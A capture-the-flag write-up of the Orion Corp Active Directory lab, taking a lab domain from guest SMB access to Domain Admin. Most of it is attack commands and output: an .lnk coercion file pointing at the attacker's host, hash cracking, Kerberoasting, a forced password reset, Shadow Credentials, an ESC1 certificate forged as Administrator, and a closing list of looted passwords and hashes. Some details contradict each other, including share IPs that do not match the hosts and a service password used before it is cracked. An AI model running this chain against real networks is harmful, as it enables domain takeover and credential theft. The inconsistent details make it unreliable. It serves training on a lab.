---
title: "HSM - AD ORION"
date: 2026-12-19
categories: [CTF, Active Directory]
tags: [active-directory, kerberoasting, adcs, esc1, shadow-credentials, ntlm-relay]
description: Full domain compromise of the Orion Corp Active Directory lab, from an anonymous SMB share to Domain Admin via NTLM theft, Kerberoasting, DACL abuse, Shadow Credentials and ADCS ESC1.
---

**Lab:** Hack Smarter Labs — *Orion Corp* (Challenge Lab, Easy)

**Type:** Active Directory → ADCS / ESC1 full domain compromise

## Techniques Used

`NTLM theft (coercion / slinky)` · `NetNTLMv2 cracking` · `Kerberoasting` · `ForceChangePassword (DACL abuse)` · `Shadow Credentials (msDS-KeyCredentialLink)` · `Pass-the-Hash` · `Credentials in files / PowerShell history` · `AD CS ESC1`

> **Attack path (TL;DR):** `guest` NTLM-theft on Uploads share → crack **b.williams** → Kerberoast **svc-onboarding** → `ForceChangePassword` **s.mitchell** → shadow-creds **m.white** (user flag) → PowerShell history loot **m.reeves** (local admin on WS-IT) → `svc-pki` creds in `Publish-CRL.ps1` → **ESC1** cert as Administrator → DC (root flag).

---

## Network / Machines

```
DC01.orion.local   -> 10.0.0.5   (Domain Controller, orion.local, CA: orion-DC01-CA)
WS-IT.orion.local  -> 10.0.0.6   (IT Workstation, domain-joined, Win11/Server 2025 build 26100)
```

SMB signing is **enabled and required** on both hosts, so SMB relay is out — we go the NTLM-theft + crack route instead.

---

## Recon

### Domain Controller — 10.0.0.5

```bash
nmap -sC -sV -p- -Pn 10.0.0.5
```

`guest` SMB auth fails and we hit name-resolution errors, so generate a hosts entry with NetExec:

```bash
nxc smb 10.0.0.5 -u 'guest' -p ''
```

![NetExec guest login against the DC](/assets/orion/01-nxc-guest-dc.png)

### IT Workstation — 10.0.0.6

```bash
nmap -sC -sV -p- -Pn 10.0.0.6
```

```bash
nxc smb 10.0.0.6 -u 'guest' -p ''
```

![NetExec guest login against WS-IT](/assets/orion/02-nxc-guest-wsit.png)

We can log in as guest without specifying a password.

---

## SMB Shares (WS-IT) — guest access

Once the FQDN is in `/etc/hosts`, `guest` can list shares on the workstation. Only **Uploads** is writable.

```bash
nxc smb WS-IT.orion.local -u 'guest' -p '' --shares
```

```
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
Company                         Company documents - all staff
IPC$            READ            Remote IPC
IT                              IT admins only
Uploads         READ,WRITE      Public Upload Share
```

![NetExec share listing on WS-IT as guest](/assets/orion/03-nxc-shares-wsit.png)

> We only have permission on the **Uploads** share — that READ/WRITE is the whole foothold.

### Work the Uploads share

```bash
smbclient //10.0.20.10/Uploads
smb> use Uploads
smb> dir
smb> get README.txt
```

![smbclient connecting to the Uploads share and pulling README.txt](/assets/orion/04-smbclient-uploads.png)

### README.txt content

```
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operations
```

Key hint: *"Files placed here are collected and processed by IT daily."* → there's a user or scheduled task that **browses these files on a timer**. That's an NTLM-coercion opportunity.

---

## Access as b.williams (NTLM theft / coercion)

Idea: drop a file into the writable share that forces Windows to authenticate to us over SMB (a UNC path in an icon/shortcut). When the "daily processing" account browses the folder, it leaks a NetNTLMv2 hash — no user interaction needed.

**1. Start the listener**

```bash
sudo responder -I tun0
```

![Responder starting up and listening on tun0](/assets/orion/05-responder-start.png)

**2. Plant the bait with NetExec's `slinky` module** (creates a `.lnk` whose icon points to a UNC path on our box)

```bash
nxc smb WS-IT.orion.local -u 'guest' -p '' -M slinky --options
```

![Slinky module options](/assets/orion/06-slinky-options.png)

```bash
nxc smb WS-IT.orion.local -u 'guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=ticket-0a137 SHARES=Uploads
```

> Flag breakdown: `smb` = protocol, `WS-IT.orion.local` = target, `-u guest -p ''` = blank guest login, `-M slinky` = run the slinky module, `-o SERVER=/NAME=/SHARES=` = where the icon points, the `.lnk` name, and which share to drop it in.
>
> Alternative generator: `ntlm_theft` (`git clone https://github.com/Greenwolf/ntlm_theft` → `python3 ntlm_theft.py -g all -s <IP> -f invoice`) then `mput *` into Uploads. `.url` and `.library-ms` tend to be the most reliable on modern Windows.

![Slinky dropping the .lnk file onto the Uploads share](/assets/orion/07-slinky-lnk-created.png)

**3. Wait for the daily processing** — Responder catches the NetNTLMv2 hash of **b.williams**.

![Responder capturing b.williams' NetNTLMv2 hash](/assets/orion/08-responder-hash-caught.png)

**4. Crack it offline**

```bash
hashcat -m 5600 b.williams.hash /usr/share/wordlists/rockyou.txt
```

→ password: **`williams123`**

**5. Verify**

```bash
nxc smb WS-IT.orion.local -u 'b.williams' -p 'williams123' --shares
```

![NetExec confirming b.williams' creds and listing shares](/assets/orion/09-nxc-bwilliams-shares.png)

Now we also have READ on the **Company** share.

Optional RDP:

```bash
xfreerdp /v:10.0.0.6 /u:b.williams /p:williams123 /cert:ignore +clipboard /dynamic-resolution
```

---

## BloodHound Enumeration (as b.williams)

```bash
nxc ldap 10.0.0.5 -u 'svc-onboarding' -p 'password2510' --bloodhound --collection All --dns-server 10.0.0.5
```

- b.williams has no direct escalation / lateral path.

![BloodHound graph showing b.williams has no direct path](/assets/orion/10-bloodhound-bwilliams.png)

- **Administrator** is the only Domain Admin.

![BloodHound query confirming Administrator is the only Domain Admin](/assets/orion/11-bloodhound-domainadmins.png)

- **svc-onboarding** is Kerberoastable (has an SPN).

![BloodHound confirming svc-onboarding is Kerberoastable](/assets/orion/12-bloodhound-kerberoastable.png)

---

## Access as svc-onboarding (Kerberoasting)

First grab the Company share (nothing useful — just PDFs):

```bash
smbclient -U 'b.williams' //10.0.20.10/Company
smb> use Company
smb> mget *
```

![smbclient pulling files from the Company share](/assets/orion/13-smbclient-company-kerberoast.png)

Kerberoast svc-onboarding:

```bash
impacket-GetUserSPNs 'orion.local/b.williams:williams123' -dc-ip 10.0.0.5 -request -outputfile hashes.txt
```

![GetUserSPNs requesting svc-onboarding's Kerberos ticket](/assets/orion/14-getuserspns-output.png)

Crack the hash:

```bash
hashcat hash.txt /usr/share/wordlists/rockyou.txt
```

→ password: **`password2510`**

Verify (authenticates, but no new shares):

```bash
nxc smb DC01.orion.local -u 'svc-onboarding' -p 'password2510' --shares
```

![NetExec confirming svc-onboarding's creds on the DC](/assets/orion/15-nxc-svconboarding-shares.png)

### What svc-onboarding can do

In BloodHound, mark **svc-onboarding** as owned. It has **ForceChangePassword** over three users (it "creates and resets staff accounts"). This is the pivot.

![BloodHound showing svc-onboarding's ForceChangePassword rights over three users](/assets/orion/16-bloodhound-forcechangepassword.png)

**Shortest Path from Owned** shows the chain:
`svc-onboarding` → reset **s.mitchell** (member of `helpdeskops-tier2`) → `s.mitchell` has **GenericWrite** over **m.white** → **m.white** is in `WS-IT-RemoteAccess` → remote session on the workstation.

![BloodHound Shortest Path from Owned showing the full chain to WS-IT](/assets/orion/17-bloodhound-shortestpath.png)

> **Note on domain user list** (from enumeration): `svc-pki` (**AD CS / PKI service account — ESC path**), `svc-onboarding` (owned), plus j.carter, s.mitchell, d.brooks, m.reeves, m.white, d.miller, etc. Pre-auth check (`impacket-GetNPUsers … -request`) found **no AS-REP roastable** users, and password spraying `williams123` across the user list got no hits.

---

## Access as s.mitchell (ForceChangePassword)

Reset the password using svc-onboarding's rights:

```bash
net rpc password "s.mitchell" "Pwned123@!" -U "orion.local"/"svc-onboarding"%"password2510" -S "DC01.orion.local"
```

Verify:

```bash
nxc smb DC01.orion.local -u 's.mitchell' -p 'Pwned123@!' --shares
```

![NetExec confirming s.mitchell's reset password](/assets/orion/18-nxc-smitchell-shares.png)

> s.mitchell is in **HELPDESKOPS-TIER2**, which has **GenericWrite** over **m.white** and **d.miller**. GenericWrite over a user → Targeted Kerberoast or Shadow Credentials.

---

## Shell as m.white (GenericWrite → Shadow Credentials)

### Attempt 1 — Targeted Kerberoast (fails)

```bash
targetedKerberoast.py -v -d 'orion.local' -u 's.mitchell' -p 'Pwned123@!' --dc-ip 10.0.0.5
```

First try fails (stronger auth required).

![Targeted Kerberoast failing, stronger auth required](/assets/orion/19-targetedkerberoast-fail.png)

Retry over LDAPS — this time it returns a ticket, but it's **AES (etype 18)**, which we can't crack.

```bash
targetedKerberoast.py -v -d 'orion.local' -u 's.mitchell' -p 'Pwned123@!' --dc-ip 10.0.0.5 --use-ldaps
```

![Targeted Kerberoast over LDAPS returning an uncrackable AES ticket](/assets/orion/20-targetedkerberoast-aes-ticket.png)

### Attempt 2 — Shadow Credentials (works)

GenericWrite also lets us write **m.white**'s `msDS-KeyCredentialLink`. Add a key pair → authenticate via PKINIT → recover the NT hash. Certipy does the whole thing with `shadow auto`:

```bash
certipy shadow auto -u 's.mitchell' -p 'Pwned123@!' -account 'm.white' -dc-ip DC01.orion.local -ns 10.0.0.5
```

→ **m.white** NT hash: `1b4f4e8d871ad063ffded46cc620bbf6`

![Certipy shadow auto recovering m.white's NT hash](/assets/orion/21-certipy-shadow-auto.png)

Verify (Pass-the-Hash):

```bash
nxc smb DC01.orion.local -u 'm.white' -H '1b4f4e8d871ad063ffded46cc620bbf6' --shares
```

![NetExec Pass-the-Hash as m.white](/assets/orion/22-nxc-mwhite-pth-shares.png)

### User flag — WinRM as m.white

m.white is in `WS-IT-RemoteAccess`, so evil-winrm works (PtH):

```bash
evil-winrm -i WS-IT.orion.local -u m.white -H '1b4f4e8d871ad063ffded46cc620bbf6'
# C:\Users\m.white\Desktop\user.txt
```

---

## Access as m.reeves (PowerShell history loot)

While enumerating the WinRM shell, read m.white's PowerShell console history — it contains plaintext creds:

```powershell
type "C:/Users/m.white/APPDATA/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
```

→ **m.reeves : `Pa$$word!123`**

Verify against the DC:

```bash
nxc smb DC01.orion.local -u 'm.reeves' -p 'Pa$$word!123' --shares
```

![NetExec confirming m.reeves' creds on the DC](/assets/orion/23-nxc-mreeves-shares.png)

BloodHound: **m.reeves** is in **ws-it-admins** and **ws-it-remoteaccess** → local admin on WS-IT.

![BloodHound showing m.reeves as local admin on WS-IT](/assets/orion/24-bloodhound-mreeves-localadmin.png)

Optional: `evil-winrm -i 10.0.0.6 -u m.reeves -p 'Pa$$word!123'`

---

## Access as svc-pki (creds in IT share)

As local admin on WS-IT, m.reeves now has READ/WRITE on **ADMIN$ / C$ / IT**:

```bash
nxc smb 10.0.0.5 -u 'm.reeves' -p 'Pa$$word!123' --shares
```

![NetExec showing m.reeves' expanded share access on WS-IT](/assets/orion/25-nxc-mreeves-wsit-shares.png)

Pull the IT share:

```bash
smbclient -U 'm.reeves' \\10.0.0.5\IT
smb> mget *
```

Inside `Scripts/Publish-CRL.ps1` there are hardcoded creds for the PKI service account:

→ **svc-pki : `Pki@Orion2026!`**

![smbclient pulling the IT share, including Publish-CRL.ps1](/assets/orion/26-smbclient-it-share-publishcrl.png)

Verify:

```bash
nxc smb 10.0.0.6 -u 'svc-pki' -p 'Pki@Orion2026!' --shares
```

![NetExec confirming svc-pki's creds](/assets/orion/27-nxc-svcpki-shares.png)

BloodHound: **svc-pki** is a **Certificate Enrollee** → time to enumerate ADCS.

![BloodHound showing svc-pki as a Certificate Enrollee](/assets/orion/28-bloodhound-svcpki-enrollee.png)

---

## Shell as Administrator (AD CS — ESC1)

### Enumerate ADCS

```bash
certipy find -u 'svc-pki@orion.local' -p 'Pki@Orion2026!' -dc-ip 10.0.0.5 -target DC01.orion.local -vulnerable
```

![Certipy find enumerating the CA and certificate templates](/assets/orion/29-certipy-find-esc1.png)

Result — the **OrionAuth** template is **ESC1**:

```
[!] Vulnerabilities
      ESC1 : Enrollee supplies subject and template allows client authentication.
```

Key template facts: `Enrollee Supplies Subject = true`, `Client Authentication = true`, `Requires Manager Approval = false`, enrollment right for `ORION.LOCAL\svc-pki`.

> **ESC1**: the template lets a low-priv enrollee specify an arbitrary subject (SAN/UPN) *and* allows client authentication → request a cert **as the Domain Admin**.

### Exploit ESC1

```bash
certipy-ad req -u 'svc-pki@orion.local' -p 'Pki@Orion2026!' \
  -ca 'orion-DC01-CA' \
  -template 'OrionAuth' \
  -upn 'administrator@orion.local' \
  -sid 'S-1-5-21-285037524-3800758587-3641439792-500' \
  -dc-ip 10.0.0.5
```

![Certipy requesting a certificate as the Administrator](/assets/orion/30-certipy-req-esc1.png)

Authenticate with the cert (PKINIT) → recover Administrator NTLM hash:

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.0.5
```

→ **Administrator** hash: `aad3b435b51404eeaad3b435b51404ee:54c9fa5ad8849c9414602fe021314d49`

![Certipy auth recovering the Administrator NT hash](/assets/orion/31-certipy-auth-adminhash.png)

### Root flag — DC as Administrator (PtH)

```bash
evil-winrm -i DC01.orion.local -u Administrator -H '54c9fa5ad8849c9414602fe021314d49'
```

```
C:\Users\Administrator\Desktop\root.txt
```

**Domain compromised.** 🏁

---

## Appendix — Loot

### users.txt

```
j.carter
s.mitchell
d.brooks
m.reeves
svc-pki
m.white
d.miller
```

### valid_creds.txt

```
b.williams      : williams123                                  (NTLM theft → hashcat)
svc-onboarding  : password2510                                 (Kerberoast → hashcat)
s.mitchell      : newP@ssword2022 / Pwned123@!                 (ForceChangePassword reset)
j.carter        : newP@ssword2022                              (ForceChangePassword reset)
d.brooks        : newP@ssword2022                              (ForceChangePassword reset)
m.white         : NT 1b4f4e8d871ad063ffded46cc620bbf6          (Shadow Credentials)
m.reeves        : Pa$$word!123                                 (PowerShell history)
svc-pki         : Pki@Orion2026!                               (Publish-CRL.ps1 in IT share)
Administrator   : NT 54c9fa5ad8849c9414602fe021314d49          (ESC1 → PKINIT)
```
